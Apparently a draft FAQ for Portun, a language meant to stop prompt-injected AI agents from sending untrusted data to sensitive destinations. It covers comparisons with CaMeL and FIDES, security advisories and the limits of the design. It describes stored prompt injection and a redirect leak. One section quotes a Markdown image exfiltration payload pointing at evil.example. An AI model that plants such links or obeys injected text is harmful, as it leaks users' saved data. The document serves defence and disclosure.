# Questions to expect (draft answers)

Answers for the comment threads. Every answer points at the page that backs it.

## Why a new language and not a library?

Because a library in Python can be walked around. Any line of an ordinary Python program can
open a socket or start a process, and a taint-tracking library only sees the paths that use
it. In Portun the only way to the outside is a declared `extern` function, so the rule holds
for the whole program, and the checker can refuse the program before it runs.

A library can do this in a host language with a strong static type system: Language-Based
Agent Control does it in Haskell. Python has no such checker to borrow. Portun keeps
Python's syntax and calls Python modules through a controlled boundary, so the new part is
small: the part of an agent that touches untrusted data and acts.

The cost is real: a new tool to install, a second file type, and no ecosystem of its own.
[Why Portun exists](../why.md), section 9.

## How is it different from CaMeL and FIDES?

Portun builds on both and would not exist without them.

- **CaMeL** (https://arxiv.org/abs/2503.18813): a privileged model writes a program from the
  user's request, and a custom interpreter tracks where values came from and enforces
  policies before each tool call. Portun takes the split (a program is the plan, a model
  that reads untrusted text has no tools) and the labels. The difference: in Portun the
  program is written ahead of time, and a static checker judges it before it runs. CaMeL
  has a model write the plan for each request; Portun ships no planner, though a model can
  write the program, as a planner did in the [AgentDojo runs](../agentdojo/results.md).
- **FIDES** (https://arxiv.org/abs/2505.23643): integrity and confidentiality labels that
  propagate through an agent's work, with policies on tool calls, released as an
  experimental middleware feature of Microsoft Agent Framework. The difference: FIDES
  enforces inside one framework while the agent runs; Portun is a language, independent of
  model and framework, and reports a violation before the run.

Both have results on a public benchmark, and Portun now has AgentDojo's, with one model
and one attack and CaMeL's numbers as context ([results](../agentdojo/results.md)). Most of
the tasks Portun did not finish stopped at an approval that nobody answered.
[Why Portun exists](../why.md), section 4, also covers Language-Based
Agent Control and the LLMbda calculus, which has a machine-checked proof.

## What about agents where the model chooses the tools?

They do not fit in v0.1, and the documentation says so. The plan is code written (or
reviewed) ahead of time.

Two things are possible today. A model may choose among options the developer wrote, by
matching its answer against a trusted list (`allowlist.match`). And a person may approve a
value (`human.approve`, `human.confirm`).

The planned answer follows CaMeL: a privileged model writes a Portun program from the
user's trusted request, the checker judges it, and only then does it run. That is a plan,
not a feature. [README](../../README.md), "What Portun is not".

## Why was there a High advisory on the first day?

Because the first release had serious faults, and a review found them within a day.

- The checker and the runtime let untrusted data choose a destination in two ways: through
  an address assembled from many allow-list matches, and through the parameters of a helper
  function called under a condition.
- The definitions that ship with Portun labelled text read back from a file, and the output
  of a command, as trusted. That is stored prompt injection: one run saves what a model
  wrote from a web page, and the next run acts on it.
- The second release fixed the shipped definitions, but a program that still carried an old
  copy was accepted as before, so it took another release to reject those.

Advisory:
https://github.com/vahapogut/portun/security/advisories/GHSA-9476-pw48-2w23. Version 0.1.3
fixes them. The [changelog](../../CHANGELOG.md) lists every
fix.

There was one more after that. Before 0.2.0, `fetch` and `post` followed a redirect to
another server, and what came back counted as public, so a server a program had fetched
from could send the request on to a service inside the network and the page could reach a
public sink. I found it in my own trial of 0.2.0 before its release. 0.2.0 follows no
redirect to another host or port and labels what a request returns private; use 0.2.0 or
later. Advisory:
https://github.com/vahapogut/portun/security/advisories/GHSA-mhcc-p2rc-95cg (severity Moderate).

Every version before 0.2.0 is yanked on PyPI, so `pip install portun` gives 0.2.0 or later.

What it means for trust: the guarantees are backed by tests and a written
[security review](../security-review.md), not by a proof. More findings are likely, and
reports are welcome ([SECURITY.md](../../SECURITY.md)).

## Who reviewed it?

The review that found the first-day problems was not an independent audit. It was the
maintainer's own review. No independent security audit has been done. Until one is, treat
the guarantees as claims with tests behind them. Each design decision is recorded in
[DECISIONS.md](../DECISIONS.md).

## What if another program reads what the agent wrote?

Then what happens is outside Portun's view, and the same review showed it on our own
example. A model that obeys the attacker put
`![x](https://evil.example/c.png?d=<the saved notes>)` into the notes. The research agent
wrote it to `notes.md`. The agent made no request and `portun check` had nothing to object
to: the file was the right one, and content may be untrusted. A Markdown viewer that loads
remote images would have sent the notes on opening the file.

The example now removes images, HTML and unlisted Markdown links before it writes, with a
test. After that nothing loads by itself in the renderers that were tried. The addresses stay in the notes as text, and a viewer that turns a bare address into a link (GitHub-flavoured Markdown does) makes it clickable. A person who clicks such a link sends what the address carries. Extensions of a single viewer, such as diagram blocks, were not tried.

Since 0.3.0 the step ships as a function (`defuse`, `use std.markdown`) that a program calls.
That is a call in the plan, not a rule of the checker. Portun follows a value up
to the sink; a file that a viewer, a browser, a spreadsheet or a shell acts on needs
encoding for that reader, and today the developer has to know that.
[Threat model](../threat-model.md), "Limits of the protection";
[friction log](../friction-log.md), entry 17.

## Who maintains it?

One person, in their own time: https://github.com/vahapogut. There is no company behind it
and no funding. The license is Apache 2.0.

## How can I contribute?

- Break it. A program that `portun check` accepts and that lets untrusted data reach a
  sensitive parameter is the most valuable report. Report it privately
  ([SECURITY.md](../../SECURITY.md)).
- Write an agent and say what got in the way. [The friction log](../friction-log.md) is the
  list so far.
- Code: [CONTRIBUTING.md](../../CONTRIBUTING.md). Tests come first for every security rule,
  and no change may weaken an invariant.

## More questions that are likely

**Does it stop jailbreaks?** No. It does not try to recognize malicious text, and it assumes
the model is fooled. It limits what a fooled model can cause.

**Can untrusted text still appear in what the agent sends?** Yes. An injected sentence can
end up in a summary or a reply. It cannot choose where that goes or whether it is sent.
[Threat model](../threat-model.md), "Limits of the protection".

**What if my declaration is wrong?** Then Portun is wrong with you. The declarations of
your own modules are believed. Portun checks the parameters of a declaration against the
Python function, and its own modules against the shipped definitions.

**Is it fast?** It is a tree-walking interpreter and has not been measured. The time of an
agent goes to the model and the network.

**Which models?** Anthropic and OpenAI through their SDKs, and a fake provider for tests.
[LLM calls](../llm.md).
